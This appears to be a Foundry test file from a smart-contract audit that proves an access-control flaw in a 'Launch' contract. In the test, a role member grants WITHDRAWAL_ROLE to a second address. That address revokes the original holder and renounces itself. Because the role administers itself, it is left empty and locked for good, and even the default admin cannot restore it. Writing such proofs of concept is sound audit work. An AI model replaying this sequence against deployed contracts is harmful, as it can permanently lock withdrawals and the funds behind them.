// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";

contract Exploit_530_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address A = testWithdrawalAddress; // initial WITHDRAWAL_ROLE member (trusted)
        uint256 pkB = 0xB0B;
        address B = vm.addr(pkB);

        _attacker(B);
        _victim(A);
        _protocol(address(launch));

        bytes32 role = launch.WITHDRAWAL_ROLE();

        // A (trusted withdrawal role member) grants role to B
        vm.prank(A);
        launch.grantRole(role, B);

        // Probe before: A can update withdrawal address
        bytes memory data1 = abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0x1234));
        vm.prank(A);
        bool okBefore = _probe("withdrawalRoleAction", address(launch), data1);
        assertTrue(okBefore, "before should succeed");

        // Attack: B revokes A, then B renounces itself -> role fully drained
        vm.startPrank(B);
        launch.revokeRole(role, A);
        launch.renounceRole(role, B);
        vm.stopPrank();

        // Probe after: A can no longer update withdrawal address
        bytes memory data2 = abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(0x5678));
        vm.prank(A);
        bool okAfter = _probe("withdrawalRoleAction", address(launch), data2);
        assertFalse(okAfter, "after should revert");

        // Role is fully drained
        assertEq(launch.getRoleMemberCount(role), 0, "role should be empty");

        // Permanent lock: even DEFAULT_ADMIN cannot grant WITHDRAWAL_ROLE
        // because the role admin is WITHDRAWAL_ROLE itself
        vm.prank(admin.addr);
        vm.expectRevert();
        launch.grantRole(role, address(0x9999));
    }
}
